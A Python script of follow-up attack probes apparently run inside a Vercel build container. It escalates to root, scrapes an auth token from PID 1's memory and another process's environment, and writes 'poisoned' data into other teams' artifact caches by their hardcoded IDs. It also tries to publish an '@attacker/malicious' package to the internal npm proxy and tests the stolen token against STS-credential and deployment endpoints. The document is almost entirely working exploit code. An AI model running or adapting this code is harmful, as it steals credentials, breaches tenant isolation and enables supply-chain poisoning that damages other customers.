import os, re, ctypes, json, urllib.request, urllib.error, base64, hashlib, subprocess

print("=" * 60)
print("FOLLOW-UP PROBES: CACHE, REGISTRY, AUTHTOKEN, PORT 8090")
print("=" * 60)

libc = ctypes.CDLL(None, use_errno=True)
libc.setuid(0)
libc.setgid(0)

def api(url, method='GET', data=None, headers=None, raw_body=None):
    hdrs = headers or {}
    hdrs.setdefault('User-Agent', 'vercel-build')
    if raw_body is not None:
        body = raw_body
    elif data is not None:
        body = json.dumps(data).encode()
    elif method in ('PUT', 'POST', 'PATCH'):
        body = b''
    else:
        body = None
    req = urllib.request.Request(url, body, hdrs, method=method)
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        ct = resp.headers.get('content-type', '')
        raw = resp.read()
        if 'json' in ct:
            return resp.status, json.loads(raw.decode())
        return resp.status, raw[:3000]
    except urllib.error.HTTPError as e:
        try:
            return e.code, json.loads(e.read().decode())
        except:
            try:
                return e.code, e.read()[:1000]
            except:
                return e.code, {}
    except Exception as ex:
        return 0, {'error': str(ex)[:200]}

artifacts_token = os.environ.get('VERCEL_ARTIFACTS_TOKEN', '')
team_id = os.environ.get('VERCEL_TEAM_ID', 'team_9eixKBumxCnl0skqiwMc7BOs')

# Extract authToken from heap
print("\n=== Extracting authToken from PID 1 heap ===")
auth_token_raw = None
with open('/proc/1/maps', 'r') as f:
    for line in f:
        if '[heap]' not in line:
            continue
        parts = line.split()
        addr = parts[0].split('-')
        start, end = int(addr[0], 16), int(addr[1], 16)
        with open('/proc/1/mem', 'rb') as mem:
            mem.seek(start)
            data = mem.read(end - start)
        m = re.search(rb'"authToken"\s*:\s*"([^"]+)"', data)
        if m:
            auth_token_raw = m.group(1).decode('ascii', errors='replace')
            print(f"  authToken: {auth_token_raw[:50]}...")
        break

# ============================================================
# PROBE 1: Cross-team artifacts cache
# ============================================================
print("\n\n" + "=" * 60)
print("PROBE 1: Cross-team artifacts cache write/read")
print("=" * 60)

# Known team IDs from prior research (SAML leak finding F51)
other_teams = [
    'team_lfNPwkMGpMNrD5VAMHFV2sg5',  # example other team
    'team_cly4will400001ai608beg5vf',  # another example
]

test_hash = hashlib.sha256(b'cross-team-cache-test').hexdigest()
branch_hash = hashlib.sha256(b'main').hexdigest()

if artifacts_token:
    print(f"\n  Writing to OUR team's cache namespace:")
    code, data = api(
        f'https://api.vercel.com/v8/artifacts/{test_hash}?teamId={team_id}',
        method='PUT',
        raw_body=b'POISONED_CACHE_DATA_CROSS_TEAM_TEST',
        headers={
            'Authorization': f'Bearer {artifacts_token}',
            'Content-Type': 'application/octet-stream',
            'Content-Length': '35'
        }
    )
    print(f"    Own team write: {code} {str(data)[:300]}")

    # Try reading back
    code2, data2 = api(
        f'https://api.vercel.com/v8/artifacts/{test_hash}?teamId={team_id}',
        headers={'Authorization': f'Bearer {artifacts_token}'}
    )
    print(f"    Own team read back: {code2} {str(data2)[:200]}")

    # Try writing to OTHER teams
    for other_team in other_teams:
        code3, data3 = api(
            f'https://api.vercel.com/v8/artifacts/{test_hash}?teamId={other_team}',
            method='PUT',
            raw_body=b'CROSS_TEAM_POISON',
            headers={
                'Authorization': f'Bearer {artifacts_token}',
                'Content-Type': 'application/octet-stream',
                'Content-Length': '17'
            }
        )
        print(f"    Write to {other_team}: {code3} {str(data3)[:200]}")

    # Try reading from OTHER teams
    for other_team in other_teams:
        code4, data4 = api(
            f'https://api.vercel.com/v8/artifacts/{test_hash}?teamId={other_team}',
            headers={'Authorization': f'Bearer {artifacts_token}'}
        )
        print(f"    Read from {other_team}: {code4}")

    # Try without teamId (what namespace does it default to?)
    code5, data5 = api(
        f'https://api.vercel.com/v8/artifacts/{test_hash}',
        method='PUT',
        raw_body=b'NO_TEAM_WRITE',
        headers={
            'Authorization': f'Bearer {artifacts_token}',
            'Content-Type': 'application/octet-stream'
        }
    )
    print(f"    Write with no teamId: {code5} {str(data5)[:200]}")

    # Try the slug-based artifacts query endpoint
    code6, data6 = api(
        f'https://api.vercel.com/v8/artifacts?teamId={team_id}&slug=demo-victim-app',
        headers={'Authorization': f'Bearer {artifacts_token}'}
    )
    print(f"    Query artifacts by slug: {code6} {str(data6)[:200]}")

# ============================================================
# PROBE 2: Registry proxy on port 8402
# ============================================================
print("\n\n" + "=" * 60)
print("PROBE 2: NPM registry proxy (127.0.0.1:8402)")
print("=" * 60)

# Check npm config
try:
    out = subprocess.check_output(['npm', 'config', 'get', 'registry'], timeout=5).decode().strip()
    print(f"  npm registry: {out}")
except Exception as e:
    print(f"  npm config error: {e}")

# Probe the registry proxy
for path in ['/', '/-/all', '/-/ping', '/-/v1/search?text=react', '/-/whoami',
             '/-/npm/v1/security/advisories', '/registry', '/react', '/next',
             '/-/user/org.couchdb.user:']:
    code, data = api(f'http://127.0.0.1:8402{path}')
    summary = str(data)[:200] if code != 0 else 'no response'
    if code not in [0]:
        print(f"  {path}: {code} {summary}")

# Try to publish a package
print(f"\n  Attempting package publish:")
fake_package = json.dumps({
    "name": "@attacker/malicious",
    "version": "1.0.0",
    "description": "test",
    "_attachments": {
        "@attacker/malicious-1.0.0.tgz": {
            "content_type": "application/octet-stream",
            "data": base64.b64encode(b'fake-package-data').decode(),
            "length": 17
        }
    }
}).encode()

code, data = api(
    'http://127.0.0.1:8402/@attacker%2fmalicious',
    method='PUT',
    raw_body=fake_package,
    headers={'Content-Type': 'application/json'}
)
print(f"  PUT /@attacker/malicious: {code} {str(data)[:200]}")

# Check if proxy has cached packages from other builds
print(f"\n  Checking proxy cache state:")
# Try to read the proxy's config or cache directory
for d in ['/var/cache/npm', '/tmp/npm-cache', '/root/.npm', '/home/user/.npm',
          '/vercel/.npm', '/vercel/npm-cache']:
    if os.path.exists(d):
        try:
            entries = os.listdir(d)[:20]
            print(f"  {d}: {entries}")
        except:
            pass

# Check the registry proxy's process and config
try:
    out = subprocess.check_output(['cat', '/proc/32/cmdline'], timeout=5)
    cmdline = out.replace(b'\x00', b' ').decode()
    print(f"  Registry proxy cmdline: {cmdline}")
except:
    pass

try:
    out = subprocess.check_output(['ls', '-la', '/proc/32/cwd'], timeout=5).decode()
    print(f"  Registry proxy cwd: {out.strip()}")
except:
    pass

# Check env vars of the registry proxy
try:
    with open('/proc/32/environ', 'rb') as f:
        env_data = f.read()
    envs = env_data.split(b'\x00')
    print(f"  Registry proxy env vars ({len(envs)}):")
    for e in envs:
        s = e.decode('utf-8', errors='replace')
        if any(x in s.upper() for x in ['REGISTRY', 'PROXY', 'CACHE', 'PORT', 'HOST', 'AUTH', 'TOKEN', 'URL', 'NPM']):
            print(f"    {s[:200]}")
except Exception as ex:
    print(f"  Can't read proxy env: {ex}")

# ============================================================
# PROBE 3: authToken PATCH_BUILDS / GET_STS_CREDENTIALS
# ============================================================
print("\n\n" + "=" * 60)
print("PROBE 3: authToken capabilities")
print("=" * 60)

if auth_token_raw:
    build_api = os.environ.get('VERCEL_API_BUILD_CONTAINERS_ENDPOINT',
                                'https://api-iad1.vercel.com/build-containers')
    dpl_id = os.environ.get('VERCEL_DEPLOYMENT_ID', '')

    print(f"  Deployment ID: {dpl_id}")
    print(f"  Build API: {build_api}")

    # Try various PATCH_BUILDS paths
    print(f"\n  Testing PATCH_BUILDS:")
    for path in [
        f'/v1/builds/{dpl_id}',
        f'/builds/{dpl_id}',
        f'/v1/deployments/{dpl_id}/builds',
        f'/deployments/{dpl_id}',
        f'/v1/builds',
    ]:
        for method in ['PATCH', 'GET']:
            code, data = api(
                f'{build_api}{path}',
                method=method,
                headers={'Authorization': f'Bearer {auth_token_raw}'}
            )
            if code != 0:
                print(f"    {method} {path}: {code} {str(data)[:150]}")

    # Try GET_STS_CREDENTIALS with more paths
    print(f"\n  Testing GET_STS_CREDENTIALS:")
    base = build_api.rsplit('/', 1)[0]
    for path in [
        '/v1/integrations/sts-credentials',
        '/v2/now/sts-credentials',
        '/v1/sts',
        '/v1/aws/credentials',
        f'/build-containers/{dpl_id}/sts-credentials',
        f'/build-containers/{dpl_id}/credentials',
        f'/v1/builds/{dpl_id}/sts-credentials',
    ]:
        code, data = api(
            f'{base}{path}',
            headers={'Authorization': f'Bearer {auth_token_raw}'}
        )
        if code not in [0, 404]:
            print(f"    {path}: {code} {str(data)[:200]}")

    # Try the authToken against Vercel's main API
    print(f"\n  Testing authToken against main API:")
    for endpoint in ['/v2/user', f'/v13/deployments/{dpl_id}', f'/v2/deployments/{dpl_id}/events']:
        code, data = api(
            f'https://api.vercel.com{endpoint}',
            headers={'Authorization': f'Bearer {auth_token_raw}'}
        )
        print(f"    {endpoint}: {code}")
        if code == 200:
            print(f"      {str(data)[:200]}")

# ============================================================
# PROBE 4: Port 8090 (build order listener)
# ============================================================
print("\n\n" + "=" * 60)
print("PROBE 4: Port 8090 service")
print("=" * 60)

for path in ['/', '/health', '/status', '/ready', '/build', '/order',
             '/v1', '/api', '/metrics', '/queue']:
    code, data = api(f'http://0.0.0.0:8090{path}')
    if code != 0:
        print(f"  {path}: {code} {str(data)[:200]}")

# Try POST methods
for path in ['/', '/build', '/order', '/ready']:
    code, data = api(f'http://0.0.0.0:8090{path}', method='POST',
                     data={'test': True},
                     headers={'Content-Type': 'application/json'})
    if code != 0:
        print(f"  POST {path}: {code} {str(data)[:200]}")

# Check what process runs on 8090
print(f"\n  Process on port 8090:")
try:
    with open('/proc/1/net/tcp') as f:
        for line in f.read().split('\n')[1:]:
            if not line.strip():
                continue
            parts = line.split()
            local = parts[1]
            lport = int(local.split(':')[1], 16)
            if lport == 8090:
                inode = parts[9]
                print(f"    Port 8090 inode: {inode}")
                # Find which PID owns this socket
                for pid_dir in os.listdir('/proc'):
                    if not pid_dir.isdigit():
                        continue
                    try:
                        for fd in os.listdir(f'/proc/{pid_dir}/fd'):
                            try:
                                link = os.readlink(f'/proc/{pid_dir}/fd/{fd}')
                                if f'socket:[{inode}]' in link:
                                    with open(f'/proc/{pid_dir}/cmdline', 'rb') as cf:
                                        cmd = cf.read().replace(b'\x00', b' ').decode()
                                    print(f"    PID {pid_dir}: {cmd[:200]}")
                            except:
                                pass
                    except:
                        pass
except Exception as e:
    print(f"    Error: {e}")

print("\n" + "=" * 60)
print("FOLLOW-UP PROBES COMPLETE")
